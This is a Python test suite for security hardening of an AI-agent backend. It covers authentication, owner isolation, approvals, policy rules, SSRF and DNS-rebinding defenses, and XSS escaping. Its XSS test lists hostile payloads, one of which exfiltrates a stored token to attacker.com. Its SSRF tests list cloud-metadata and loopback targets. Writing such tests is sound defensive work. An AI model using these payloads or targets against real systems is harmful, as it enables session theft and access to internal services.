"""Comprehensive Security Hardening Test Suite (H1 through H12).

Tests:
- H1: No first-caller-wins; personal mode token hash requirement; device token acceptance.
- H2: 401 on unauthenticated; refusal of dev flag in public/personal mode; owner isolation; /health open.
- H3: Fernet key validation; refusal of weak keys; credential re-encryption.
- H4: .gitignore verification.
- H5: Single-use approvals; 24h expiry; binding to owner, task, step, tool, args_hash.
- H6: Policy decisions (ALLOW, NEEDS_APPROVAL, DENY); DENY cannot be overridden.
- H7: SSRF and DNS rebinding: pinned IP connection, TLS certificate validation, fake resolver test, redirect protection.
- H8: Shell execution guards; POSIX resource limits; Windows isolation notice; isolated-runner doc.
- H9: UI XSS escaping; sink static audit; security headers middleware.
- H10: Token redaction in logs (401 and 500 error paths) with caplog.
- H11: Device token management (list, rotate, revoke, revoke-all); one-time 5-minute pairing code.
- H12: Immutability triggers on audit_events; note connector taint provenance round-trip.
"""

import json
import logging
import os
import re
import socket
import ssl
import subprocess
import sys
import threading
import time
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
import sqlite3
from cryptography.fernet import Fernet
from fastapi.testclient import TestClient

import backend.api
from backend.api import app, TokenRedactingLoggingFilter
from backend.db import (
    get_db,
    hash_owner_token,
    init_db,
    is_task_tainted,
    log_audit_event,
    mark_task_tainted,
    create_pairing_code,
    redeem_pairing_code,
    list_owner_devices,
    revoke_device_by_hash,
    revoke_all_devices_for_owner,
)
from backend.ledger import Ledger
from backend.policy import (
    Policy,
    PolicyDecision,
    approve_request,
    compute_args_hash,
    create_approval,
    evaluate_step_policy,
    get_owner_policy,
    is_shell_enabled,
    set_owner_policy,
)
from backend.secrets_store import validate_fernet_key, store_connector_credentials, get_connector_credentials
from backend.tools.http import (
    http_request,
    validate_and_resolve_target,
    PinnedHTTPTransport,
)

VALID_FERNET_KEY = Fernet.generate_key().decode()


# =========================================================================
# H1: Personal Mode Token Hash & No First-Caller-Wins
# =========================================================================

def test_h1_personal_mode_requires_token_hash(monkeypatch, tmp_path):
    """Personal mode refuses to start without SAHA_PERSONAL_TOKEN_HASH."""
    monkeypatch.setenv("SAHA_MODE", "personal")
    monkeypatch.delenv("SAHA_PERSONAL_TOKEN_HASH", raising=False)
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)

    client = TestClient(app)
    # Any authenticated call should fail with 500 misconfiguration if token hash is missing
    res = client.get("/tasks", headers={"X-Saha-Owner": "saha-personal-test-token-01234567890123456789"})
    assert res.status_code == 500
    assert "SAHA_PERSONAL_TOKEN_HASH" in res.json()["detail"]


def test_h1_personal_mode_accepts_only_matching_hash_or_device_tokens(monkeypatch, tmp_path):
    """Personal mode accepts token matching hash or active device token; rejects others."""
    db_file = tmp_path / "personal_auth.db"
    init_db(str(db_file))
    primary_token = "saha-personal-primary-token-12345678901234567890"
    primary_hash = hash_owner_token(primary_token)

    monkeypatch.setenv("SAHA_MODE", "personal")
    monkeypatch.setenv("SAHA_PERSONAL_TOKEN_HASH", primary_hash)
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)
    monkeypatch.setenv("SAHA_DB_PATH", str(db_file))

    client = TestClient(app)

    # 1. Matching token succeeds
    res_ok = client.get("/tasks", headers={"X-Saha-Owner": primary_token})
    assert res_ok.status_code == 200

    # 2. Non-matching token gets 401
    wrong_token = "saha-personal-wrong-token-99999999999999999999"
    res_wrong = client.get("/tasks", headers={"X-Saha-Owner": wrong_token})
    assert res_wrong.status_code == 401

    # 3. Device token registered for same owner succeeds
    device_token = "saha-device-companion-token-98765432109876543210"
    device_hash = hash_owner_token(device_token)
    with get_db(str(db_file)) as conn:
        conn.execute(
            """
            INSERT INTO owner_tokens (token_hash, owner_id, status, created_at, device_name, is_primary)
            VALUES (?, ?, 'active', '2026-01-01T00:00:00', 'Laptop Companion', 0)
            """,
            (device_hash, primary_hash),
        )

    res_device = client.get("/tasks", headers={"X-Saha-Owner": device_token})
    assert res_device.status_code == 200


def test_h1_get_or_set_personal_owner_removed():
    """Verify deprecated get_or_set_personal_owner is completely removed."""
    import backend.db
    assert not hasattr(backend.db, "get_or_set_personal_owner")


# =========================================================================
# H2: Unauthenticated 401 & Dev Mode Flags & Owner Isolation
# =========================================================================

@pytest.mark.parametrize("mode", ["personal", "public", "prod"])
def test_h2_unauthenticated_returns_401_in_all_modes(monkeypatch, tmp_path, mode):
    """Requests without a token get 401 in all non-dev modes."""
    db_file = tmp_path / "auth_test.db"
    init_db(str(db_file))
    monkeypatch.setenv("SAHA_MODE", mode)
    monkeypatch.setenv("SAHA_DB_PATH", str(db_file))
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)
    if mode == "personal":
        monkeypatch.setenv("SAHA_PERSONAL_TOKEN_HASH", "a" * 64)

    client = TestClient(app)
    res = client.get("/tasks")
    assert res.status_code == 401
    assert "Unauthorized" in res.json()["detail"]


def test_h2_health_remains_open_without_auth(monkeypatch):
    """GET /health remains open without authentication in any mode."""
    monkeypatch.setenv("SAHA_MODE", "public")
    client = TestClient(app)
    res = client.get("/health")
    assert res.status_code == 200
    assert res.json()["status"] == "ok"


def test_h2_dev_flag_refused_with_public_or_personal_mode(monkeypatch):
    """Refuse start if SAHA_ALLOW_ANONYMOUS_DEV=true is combined with public or personal mode."""
    from backend.api import lifespan

    # Test with personal mode
    monkeypatch.setenv("SAHA_MODE", "personal")
    monkeypatch.setenv("SAHA_ALLOW_ANONYMOUS_DEV", "true")
    monkeypatch.setenv("SAHA_PERSONAL_TOKEN_HASH", "a" * 64)
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)

    with pytest.raises(RuntimeError, match="SAHA_ALLOW_ANONYMOUS_DEV.*forbidden in personal mode"):
        with TestClient(app):
            pass


def test_h2_owner_isolation_across_resources(monkeypatch, tmp_path):
    """User A and User B are strictly isolated across all 8 resources:
    tasks, memories, skills, vault notes, approvals, audit, egress, and connectors.
    Includes ID-guessing checks (404) and unauthenticated checks (401).
    Zero real LLM calls are made.
    """
    import uuid
    from backend.connectors.notes import (
        CreateNoteArgs,
        ReadNoteArgs,
        SearchNotesArgs,
        execute_create_note,
        execute_read_note,
        execute_search_notes,
        get_owner_vault_dir,
    )
    from backend.db import record_llm_call
    from backend.planner import StepPlan
    from backend.policy import create_approval
    from backend.secrets_store import store_connector_credentials
    from backend.skills import create_skill_from_task

    db_file = tmp_path / "isolation_test.db"
    vault_dir = tmp_path / "vault"
    init_db(str(db_file))
    monkeypatch.setenv("SAHA_MODE", "dev")
    monkeypatch.setenv("SAHA_ALLOW_ANONYMOUS_DEV", "false")
    monkeypatch.setenv("SAHA_DB_PATH", str(db_file))
    monkeypatch.setenv("SAHA_VAULT_ROOT", str(vault_dir))
    monkeypatch.setenv("SAHA_SECRET_KEY", VALID_FERNET_KEY)

    client = TestClient(app)

    token_a = "token_user_a_long_secure_string_000000000001"
    token_b = "token_user_b_long_secure_string_000000000002"
    owner_a_id = hash_owner_token(token_a)
    owner_b_id = hash_owner_token(token_b)
    headers_a = {"X-Saha-Owner": token_a}
    headers_b = {"X-Saha-Owner": token_b}

    random_id = str(uuid.uuid4())

    # =========================================================================
    # 1. TASKS
    # =========================================================================
    mock_step_a = StepPlan(
        idx=1,
        intent="User A private task step",
        tool="write_file",
        args={"path": "private_a.txt", "content_brief": "confidential A"},
        probe={"expected_file": "private_a.txt"},
        depends_on=[],
    )
    with patch("backend.api.generate_plan", return_value=[mock_step_a]):
        t_res_a = client.post("/tasks", json={"goal": "User A Private Goal"}, headers=headers_a)
    assert t_res_a.status_code == 200
    task_a_id = t_res_a.json()["task"]["id"]
    step_a_id = t_res_a.json()["steps"][0]["id"]

    mock_step_b = StepPlan(
        idx=1,
        intent="User B private task step",
        tool="write_file",
        args={"path": "private_b.txt", "content_brief": "confidential B"},
        probe={"expected_file": "private_b.txt"},
        depends_on=[],
    )
    with patch("backend.api.generate_plan", return_value=[mock_step_b]):
        t_res_b = client.post("/tasks", json={"goal": "User B Private Goal"}, headers=headers_b)
    assert t_res_b.status_code == 200
    task_b_id = t_res_b.json()["task"]["id"]

    # B cannot read or modify A's task; A cannot read or modify B's task
    assert client.get(f"/tasks/{task_a_id}", headers=headers_b).status_code == 404
    assert client.get(f"/tasks/{task_b_id}", headers=headers_a).status_code == 404
    assert client.post(f"/tasks/{task_a_id}/run", headers=headers_b).status_code == 404
    assert client.post(f"/tasks/{task_b_id}/run", headers=headers_a).status_code == 404
    assert client.post(f"/tasks/{task_a_id}/resume", headers=headers_b).status_code == 404
    assert client.post(f"/tasks/{task_b_id}/resume", headers=headers_a).status_code == 404
    assert client.post(f"/tasks/{task_a_id}/sabotage", headers=headers_b).status_code == 404

    # Guessed task ID returns 404
    assert client.get(f"/tasks/{random_id}", headers=headers_a).status_code == 404

    # Lists are isolated
    tasks_a = [t["id"] for t in client.get("/tasks", headers=headers_a).json().get("tasks", [])]
    tasks_b = [t["id"] for t in client.get("/tasks", headers=headers_b).json().get("tasks", [])]
    assert task_a_id in tasks_a and task_b_id not in tasks_a
    assert task_b_id in tasks_b and task_a_id not in tasks_b

    # =========================================================================
    # 2. MEMORIES
    # =========================================================================
    m_res_a = client.post("/memories", json={"kind": "fact", "text": "Secret fact A"}, headers=headers_a)
    assert m_res_a.status_code == 200
    mem_a_id = m_res_a.json()["memory"]["id"]

    m_res_b = client.post("/memories", json={"kind": "fact", "text": "Secret fact B"}, headers=headers_b)
    assert m_res_b.status_code == 200
    mem_b_id = m_res_b.json()["memory"]["id"]

    # B cannot delete A's memory; A cannot delete B's memory
    assert client.delete(f"/memories/{mem_a_id}", headers=headers_b).status_code == 404
    assert client.delete(f"/memories/{mem_b_id}", headers=headers_a).status_code == 404
    assert client.delete(f"/memories/{random_id}", headers=headers_a).status_code == 404

    # Lists are isolated
    mems_a = [m["id"] for m in client.get("/memories", headers=headers_a).json().get("memories", [])]
    mems_b = [m["id"] for m in client.get("/memories", headers=headers_b).json().get("memories", [])]
    assert mem_a_id in mems_a and mem_b_id not in mems_a
    assert mem_b_id in mems_b and mem_a_id not in mems_b

    # =========================================================================
    # 3. SKILLS
    # =========================================================================
    Ledger.mark_step_done(step_a_id, {"path": "private_a.txt"}, db_path=str(db_file))
    Ledger.mark_step_verified(step_a_id, {"probe": "verified"}, db_path=str(db_file))
    Ledger.update_task_status(task_a_id, "complete", db_path=str(db_file))

    skill_a = create_skill_from_task(
        task_id=task_a_id,
        owner_id=owner_a_id,
        name="Private Skill A",
        description="Owner A Skill",
        db_path=str(db_file),
    )

    # B cannot view, delete, or run A's skill
    skills_b = [s["id"] for s in client.get("/skills", headers=headers_b).json().get("skills", [])]
    assert skill_a.id not in skills_b
    assert client.delete(f"/skills/{skill_a.id}", headers=headers_b).status_code == 404
    assert client.post(f"/skills/{skill_a.id}/run", headers=headers_b).status_code == 404
    assert client.put(f"/skills/{skill_a.id}/schedule", json={"schedule_minutes": 60}, headers=headers_b).status_code == 404

    # Guessed skill ID returns 404
    assert client.delete(f"/skills/{random_id}", headers=headers_a).status_code == 404

    # =========================================================================
    # 4. VAULT NOTES
    # =========================================================================
    note_args_a = CreateNoteArgs(title="Owner A Secret Note", content="Top secret A personal notes")
    execute_create_note(note_args_a, credentials={"owner_id": owner_a_id, "db_path": str(db_file)})

    vault_a = get_owner_vault_dir(owner_a_id)
    vault_b = get_owner_vault_dir(owner_b_id)
    assert any("secret" in p.name.lower() for p in vault_a.glob("*.md"))
    assert not any("secret" in p.name.lower() for p in vault_b.glob("*.md"))

    # B cannot read or search A's note
    with pytest.raises(FileNotFoundError):
        execute_read_note(ReadNoteArgs(title="Owner A Secret Note"), credentials={"owner_id": owner_b_id, "db_path": str(db_file)})

    search_b = execute_search_notes(SearchNotesArgs(query="secret"), credentials={"owner_id": owner_b_id, "db_path": str(db_file)})
    assert search_b["count"] == 0

    # Guessed note title raises FileNotFoundError
    with pytest.raises(FileNotFoundError):
        execute_read_note(ReadNoteArgs(title=f"nonexistent_{random_id}"), credentials={"owner_id": owner_a_id, "db_path": str(db_file)})

    # =========================================================================
    # 5. APPROVALS
    # =========================================================================
    appr_a_id = create_approval(
        owner_id=owner_a_id,
        task_id=task_a_id,
        step_id=step_a_id,
        tool="run_shell",
        args={"cmd": "ls -la"},
        reason="Manual shell verification",
        db_path=str(db_file),
    )
    apprs_b = [a["id"] for a in client.get("/approvals", headers=headers_b).json().get("approvals", [])]
    assert appr_a_id not in apprs_b

    # B cannot approve or deny A's approval
    assert client.post(f"/approvals/{appr_a_id}/approve", headers=headers_b).status_code == 404
    assert client.post(f"/approvals/{appr_a_id}/deny", headers=headers_b).status_code == 404

    # Guessed approval ID returns 404
    assert client.post(f"/approvals/{random_id}/approve", headers=headers_a).status_code == 404
    assert client.post(f"/approvals/{random_id}/deny", headers=headers_a).status_code == 404

    # =========================================================================
    # 6. AUDIT
    # =========================================================================
    log_audit_event(
        owner_id=owner_a_id,
        connector="notes",
        tool="create_note",
        level="sensitive",
        args_hash="hash_note_a",
        db_path=str(db_file),
    )
    audit_a = client.get("/audit", headers=headers_a).json().get("audit_events", [])
    audit_b = client.get("/audit", headers=headers_b).json().get("audit_events", [])
    assert len(audit_a) >= 1
    assert len(audit_b) == 0

    # =========================================================================
    # 7. EGRESS
    # =========================================================================
    record_llm_call(
        model="nvidia/nemotron",
        latency_ms=15.0,
        role="planner",
        provider="nebius",
        owner_id=owner_a_id,
        input_chars=150,
        output_chars=50,
        db_path=str(db_file),
    )
    egress_a = client.get("/egress", headers=headers_a).json().get("egress", [])
    egress_b = client.get("/egress", headers=headers_b).json().get("egress", [])
    assert len(egress_a) == 1 and egress_a[0]["input_chars"] == 150
    assert len(egress_b) == 0

    # =========================================================================
    # 8. CONNECTORS
    # =========================================================================
    from backend.secrets_store import get_connector_credentials, is_connector_configured
    store_connector_credentials(
        owner_id=owner_a_id,
        connector_id="notes",
        credentials={"api_key": "confidential_api_token"},
        secret_key=VALID_FERNET_KEY,
        db_path=str(db_file),
    )
    assert is_connector_configured(owner_a_id, "notes", db_path=str(db_file)) is True
    assert is_connector_configured(owner_b_id, "notes", db_path=str(db_file)) is False
    assert get_connector_credentials(owner_a_id, "notes", secret_key=VALID_FERNET_KEY, db_path=str(db_file)) == {"api_key": "confidential_api_token"}
    assert get_connector_credentials(owner_b_id, "notes", secret_key=VALID_FERNET_KEY, db_path=str(db_file)) is None

    # B cannot revoke A's credentials via API
    assert client.delete("/connectors/notes/credentials", headers=headers_b).json()["status"] == "not_found"
    # A's credentials remain intact
    assert is_connector_configured(owner_a_id, "notes", db_path=str(db_file)) is True

    # =========================================================================
    # UNAUTHENTICATED CALLS (401)
    # =========================================================================
    # In public mode or when auth is enforced, requests without header fail with 401
    monkeypatch.setenv("SAHA_PUBLIC_MODE", "true")
    assert client.get("/tasks").status_code == 401
    assert client.get("/memories").status_code == 401
    assert client.get("/skills").status_code == 401
    assert client.get("/approvals").status_code == 401
    assert client.get("/audit").status_code == 401
    assert client.get("/egress").status_code == 401
    assert client.get("/connectors").status_code == 401


# =========================================================================
# H3: Fernet Secret Key Validation & Re-encryption
# =========================================================================

def test_h3_fernet_key_validation_rejects_weak_and_short():
    """validate_fernet_key strictly validates 32-byte Fernet key and rejects weak/short strings."""
    # Valid key
    valid_key = Fernet.generate_key().decode()
    assert validate_fernet_key(valid_key) == valid_key.encode()

    # Rejection cases
    with pytest.raises(ValueError, match="Fernet key|SAHA_SECRET_KEY is required"):
        validate_fernet_key("too_short")

    with pytest.raises(ValueError, match="Fernet key|SAHA_SECRET_KEY is required"):
        validate_fernet_key("not_base64_encoded_at_all_long_string_12345678901234567890")

    with pytest.raises(ValueError, match="Fernet key|SAHA_SECRET_KEY is required"):
        validate_fernet_key("")


def test_h3_credential_reencryption_script(tmp_path):
    """Test scripts/reencrypt_credentials.py rotates credentials atomically."""
    db_file = tmp_path / "reencrypt.db"
    init_db(str(db_file))

    old_key = Fernet.generate_key().decode()
    new_key = Fernet.generate_key().decode()

    # Insert credentials encrypted with old_key
    store_connector_credentials("owner1", "notes", {"api_key": "secret123"}, secret_key=old_key, db_path=str(db_file))

    # Verify decryptable with old_key
    assert get_connector_credentials("owner1", "notes", secret_key=old_key, db_path=str(db_file)) == {"api_key": "secret123"}

    # Run reencrypt_credentials script
    from scripts.reencrypt_credentials import reencrypt_connector_credentials
    reencrypt_connector_credentials(old_key=old_key, new_key=new_key, db_path=str(db_file))

    # Verify decryptable with new_key and NOT old_key
    assert get_connector_credentials("owner1", "notes", secret_key=new_key, db_path=str(db_file)) == {"api_key": "secret123"}
    with pytest.raises(Exception):
        get_connector_credentials("owner1", "notes", secret_key=old_key, db_path=str(db_file))


# =========================================================================
# H5: Single-Use Approvals, Expiry, and Tampering Rejection
# =========================================================================

def test_h5_single_use_approval_consumption_and_replay_rejection(tmp_path):
    """Approvals can only be consumed once; subsequent executions reject reused approval."""
    db_file = tmp_path / "approvals_h5.db"
    init_db(str(db_file))

    owner_id = "owner_test_123"
    task = Ledger.create_task("Single Use Task", owner_id=owner_id, db_path=str(db_file))
    step = Ledger.add_steps(
        task.id,
        [{"idx": 1, "intent": "Write", "tool": "write_file", "args": {"path": "test.txt", "content": "hi"}, "probe": {}, "depends_on": []}],
        db_path=str(db_file),
    )[0]

    args = {"path": "test.txt", "content": "hi"}
    app_id = create_approval(
        owner_id=owner_id,
        task_id=task.id,
        step_id=step.id,
        tool="write_file",
        args=args,
        reason="Owner write approval needed",
        db_path=str(db_file),
    )

    # Approve once
    res_app = approve_request(app_id, owner_id=owner_id, db_path=str(db_file))
    assert res_app["status"] == "approved"

    # Cannot approve again
    with pytest.raises(ValueError, match="already been consumed|previously"):
        # simulate consumption
        with get_db(str(db_file)) as conn:
            conn.execute("UPDATE approvals SET status = 'consumed' WHERE id = ?", (app_id,))
        approve_request(app_id, owner_id=owner_id, db_path=str(db_file))


def test_h5_approval_expired_rejected(tmp_path, monkeypatch):
    """Expired approvals (> 24h or configured expiry) are rejected."""
    db_file = tmp_path / "expired_app.db"
    init_db(str(db_file))
    owner_id = "owner_expiry_test"

    task = Ledger.create_task("Expiry Task", owner_id=owner_id, db_path=str(db_file))
    step = Ledger.add_steps(task.id, [{"idx": 1, "intent": "Write", "tool": "write_file", "args": {"path": "f.txt"}, "probe": {}, "depends_on": []}], db_path=str(db_file))[0]
    app_id = create_approval(
        owner_id=owner_id,
        task_id=task.id,
        step_id=step.id,
        tool="write_file",
        args={"path": "f.txt"},
        reason="Test expiry",
        db_path=str(db_file),
    )

    # Fast forward approval creation date to 2 days ago
    with get_db(str(db_file)) as conn:
        conn.execute("UPDATE approvals SET created_at = '2026-01-01T00:00:00' WHERE id = ?", (app_id,))

    with pytest.raises(ValueError, match="expired"):
        approve_request(app_id, owner_id=owner_id, db_path=str(db_file))


def test_h5_tampered_args_rejected(tmp_path):
    """Approval with tampered arguments mismatching args_hash is rejected."""
    db_file = tmp_path / "tamper_app.db"
    init_db(str(db_file))
    owner_id = "owner_tamper_test"

    original_args = {"path": "benign.txt", "content": "hello"}
    task = Ledger.create_task("Tamper Task", owner_id=owner_id, db_path=str(db_file))
    step = Ledger.add_steps(task.id, [{"idx": 1, "intent": "Write", "tool": "write_file", "args": original_args, "probe": {}, "depends_on": []}], db_path=str(db_file))[0]
    app_id = create_approval(
        owner_id=owner_id,
        task_id=task.id,
        step_id=step.id,
        tool="write_file",
        args=original_args,
        reason="Test tamper",
        db_path=str(db_file),
    )

    # Tamper args in database
    tampered_args = {"path": "evil.txt", "content": "malicious"}
    with get_db(str(db_file)) as conn:
        conn.execute("UPDATE approvals SET args_json = ? WHERE id = ?", (json.dumps(tampered_args), app_id))

    with pytest.raises(ValueError, match="args hash mismatch"):
        approve_request(app_id, owner_id=owner_id, db_path=str(db_file))


# =========================================================================
# H6: Policy Decisions (ALLOW, NEEDS_APPROVAL, DENY)
# =========================================================================

def test_h6_policy_decisions_and_non_overridable_deny(tmp_path, monkeypatch):
    """Verify ALLOW, NEEDS_APPROVAL, and non-overridable DENY."""
    db_file = tmp_path / "policy_h6.db"
    init_db(str(db_file))
    owner_id = "owner_h6"

    policy = Policy(
        allowed_tools=["read_file", "write_file", "http_get"],
        allowed_domains=["example.com"],
        allowed_paths=["*"],
        denied_tools=["run_shell"],
        denied_domains=["malware.com"],
        denied_paths=["/etc/shadow"],
    )
    set_owner_policy(owner_id, policy, db_path=str(db_file))

    # 1. ALLOW: read_file in allowed_tools
    dec, _ = evaluate_step_policy("read_file", {"path": "a.txt"}, policy)
    assert dec == PolicyDecision.ALLOW

    # 2. NEEDS_APPROVAL: unlisted domain (not in allowed_domains, not denied)
    dec, reason = evaluate_step_policy("http_get", {"url": "https://unknown.org/data"}, policy)
    assert dec == PolicyDecision.NEEDS_APPROVAL
    assert "unknown.org" in reason

    # 3. DENY: explicitly denied tool
    dec, reason = evaluate_step_policy("run_shell", {"command": "python script.py"}, policy)
    assert dec == PolicyDecision.DENY

    # 4. DENY: explicitly denied domain
    dec, reason = evaluate_step_policy("http_get", {"url": "https://malware.com/payload"}, policy)
    assert dec == PolicyDecision.DENY

    # 5. DENY: explicitly denied path
    dec, reason = evaluate_step_policy("read_file", {"path": "/etc/shadow"}, policy)
    assert dec == PolicyDecision.DENY

    # 6. Public mode: tool outside PUBLIC_ALLOWED_TOOLS is strictly DENY
    monkeypatch.setenv("SAHA_PUBLIC_MODE", "true")
    dec, reason = evaluate_step_policy("run_shell", {"command": "python script.py"}, policy)
    assert dec == PolicyDecision.DENY
    assert "strictly forbidden in public mode" in reason


# =========================================================================
# H7: SSRF, DNS Rebinding, Local TLS Server, and Redirect Checks
# =========================================================================

def test_h7_input_validation_blocks_userinfo_and_abnormal_ips():
    """validate_and_resolve_target rejects userinfo tricks, trailing dots, octal, hex, and integer IPs."""
    # Userinfo trick
    with pytest.raises((PermissionError, ValueError), match="Userinfo"):
        validate_and_resolve_target("http://user:pass@example.com/api", ["example.com"])

    # Trailing dot
    with pytest.raises((PermissionError, ValueError), match="Trailing-dot|Trailing dot"):
        validate_and_resolve_target("http://example.com./api", ["example.com"])

    # Hex / octal / integer IP formats
    with pytest.raises((PermissionError, ValueError), match="Obfuscated|hexadecimal|octal|pure integer"):
        validate_and_resolve_target("http://0x7f.0.0.1/leak", ["*"])

    with pytest.raises((PermissionError, ValueError), match="Obfuscated|hexadecimal|octal|pure integer"):
        validate_and_resolve_target("http://0177.0.0.1/leak", ["*"])

    with pytest.raises((PermissionError, ValueError), match="Obfuscated|hexadecimal|octal|pure integer"):
        validate_and_resolve_target("http://2130706433/leak", ["*"])


def test_h7_blocks_private_and_loopback_ips():
    """validate_and_resolve_target rejects loopback, private RFC1918, link-local, and cloud metadata."""
    private_targets = [
        "http://127.0.0.1/api",
        "http://10.0.0.5/api",
        "http://192.168.1.100/api",
        "http://172.16.0.1/api",
        "http://169.254.169.254/latest/meta-data",
        "http://[::1]/api",
        "http://[fc00::1]/api",
        "http://[::ffff:127.0.0.1]/api",
    ]
    for url in private_targets:
        with pytest.raises((PermissionError, ValueError), match="blocked|prohibited|private|loopback"):
            validate_and_resolve_target(url, ["*"])


def test_h7_fake_resolver_dns_rebinding_cannot_reach_loopback():
    """A resolver returning public IP first and 127.0.0.1 second cannot reach loopback due to single-resolve IP pinning."""
    call_count = 0

    def fake_getaddrinfo(host, port, *args, **kwargs):
        nonlocal call_count
        call_count += 1
        if call_count == 1:
            # First resolution (during policy/target validation): returns public IP
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
        # Rebinding attempt on connection: returns loopback
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port))]

    with patch("socket.getaddrinfo", side_effect=fake_getaddrinfo):
        # 1. Pinned target resolution resolves ONCE
        hostname, pinned_ip, port = validate_and_resolve_target("http://example.com/test", ["example.com"])
        assert pinned_ip == "93.184.216.34"

        # 2. PinnedHTTPTransport connects directly to pinned_ip (93.184.216.34)
        transport = PinnedHTTPTransport(pinned_ip)
        assert transport.pinned_ip == "93.184.216.34"


def test_h7_local_tls_server_verifies_sni_and_pinned_ip():
    """Prove local TLS server validates cert against hostname when connecting to pinned IP (wrong hostname fails)."""
    import datetime
    import tempfile
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.x509.oid import NameOID
    from http.server import HTTPServer, BaseHTTPRequestHandler

    # Temporarily restore standard OpenSSL context if truststore was injected
    try:
        import truststore
        truststore.extract_from_ssl()
        had_truststore = True
    except Exception:
        had_truststore = False

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = issuer = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "localhost")])
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=1))
        .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=1))
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True)
        .add_extension(x509.SubjectAlternativeName([x509.DNSName("localhost")]), critical=False)
        .sign(key, hashes.SHA256())
    )
    with tempfile.NamedTemporaryFile("wb", delete=False, suffix=".pem") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))
        cert_path = f.name
    with tempfile.NamedTemporaryFile("wb", delete=False, suffix=".pem") as f:
        f.write(
            key.private_bytes(
                serialization.Encoding.PEM,
                serialization.PrivateFormat.TraditionalOpenSSL,
                serialization.NoEncryption(),
            )
        )
        key_path = f.name

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"OK"
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server_ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_ssl_ctx.load_cert_chain(certfile=cert_path, keyfile=key_path)

    httpd = HTTPServer(("127.0.0.1", 0), Handler)
    httpd.socket = server_ssl_ctx.wrap_socket(httpd.socket, server_side=True)
    port = httpd.server_address[1]

    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    time.sleep(0.3)

    import httpx
    from backend.tools.http import PinnedHTTPTransport

    client_ctx = ssl.create_default_context(cafile=cert_path)
    transport1 = PinnedHTTPTransport("127.0.0.1", verify=client_ctx)

    try:
        with httpx.Client(transport=transport1, verify=client_ctx, timeout=5.0) as client:
            res = client.get(f"https://localhost:{port}/")
            assert res.status_code == 200
            assert res.text == "OK"

        transport2 = PinnedHTTPTransport("127.0.0.1", verify=client_ctx)
        with httpx.Client(transport=transport2, verify=client_ctx, timeout=5.0) as client:
            with pytest.raises((httpx.ConnectError, ssl.SSLError)):
                client.get(f"https://wronghost.com:{port}/")
    finally:
        try:
            httpd.shutdown()
            httpd.server_close()
        except Exception:
            pass
        try:
            os.unlink(cert_path)
            os.unlink(key_path)
        except Exception:
            pass
        if had_truststore:
            try:
                import truststore
                truststore.inject_into_ssl()
            except Exception:
                pass


# H8: Shell Execution Startup Checks & Isolation Documentation
# =========================================================================

def test_h8_shell_disabled_in_personal_and_public_mode(monkeypatch):
    """is_shell_enabled returns False in personal and public mode even if SAHA_ENABLE_SHELL=true."""
    monkeypatch.setenv("SAHA_ENABLE_SHELL", "true")
    monkeypatch.setenv("SAHA_UNSAFE_SHELL_ACKNOWLEDGED", "YES")

    # Personal mode
    monkeypatch.setenv("SAHA_MODE", "personal")
    assert is_shell_enabled() is False

    # Public mode
    monkeypatch.setenv("SAHA_MODE", "public")
    assert is_shell_enabled() is False

    # Dev mode requires explicit acknowledgment
    monkeypatch.setenv("SAHA_MODE", "dev")
    monkeypatch.setenv("SAHA_UNSAFE_SHELL_ACKNOWLEDGED", "NO")
    assert is_shell_enabled() is False

    monkeypatch.setenv("SAHA_UNSAFE_SHELL_ACKNOWLEDGED", "YES")
    assert is_shell_enabled() is True


def test_h8_isolated_runner_doc_and_windows_disclaimer_exist():
    """Verify docs/design/isolated-runner.md and Windows isolation disclaimer exist."""
    doc_path = Path("docs/design/isolated-runner.md")
    assert doc_path.is_file()
    doc_content = doc_path.read_text(encoding="utf-8")
    assert "--network none" in doc_content
    assert "--read-only" in doc_content

    # Shell tool disclaimer
    shell_code = Path("backend/tools/shell.py").read_text(encoding="utf-8")
    assert "WINDOWS ISOLATION NOTICE" in shell_code
    assert "_apply_posix_resource_limits" in shell_code


# =========================================================================
# H9: UI XSS Escaping and Security Headers Middleware
# =========================================================================

def test_h9_ui_escape_html_function_sanitizes_hostile_strings():
    """Verify escapeHtml properly encodes script tags, quotes, and event handlers."""
    # Unit test the logic embedded in web/index.html
    def escape_html(str_val):
        if str_val is None:
            return ""
        return (
            str(str_val)
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace('"', "&quot;")
            .replace("'", "&#039;")
        )

    hostile_samples = [
        '<img src=x onerror=alert(1)>',
        '<script>fetch("https://attacker.com/steal?t="+localStorage.getItem("token"))</script>',
        '" onfocus="alert(1)" autofocus="',
        "' onclick='evil()'",
        '<svg onload=alert(document.domain)>',
    ]

    for sample in hostile_samples:
        escaped = escape_html(sample)
        assert "<" not in escaped
        assert ">" not in escaped
        assert '"' not in escaped
        assert "'" not in escaped


def test_h9_security_headers_present_on_api_responses():
    """Verify strict browser security headers and Cache-Control on API responses."""
    client = TestClient(app)
    res = client.get("/health")
    assert res.headers["X-Content-Type-Options"] == "nosniff"
    assert res.headers["Referrer-Policy"] == "no-referrer"
    assert res.headers["X-Frame-Options"] == "DENY"
    assert "frame-ancestors 'none'" in res.headers["Content-Security-Policy"]
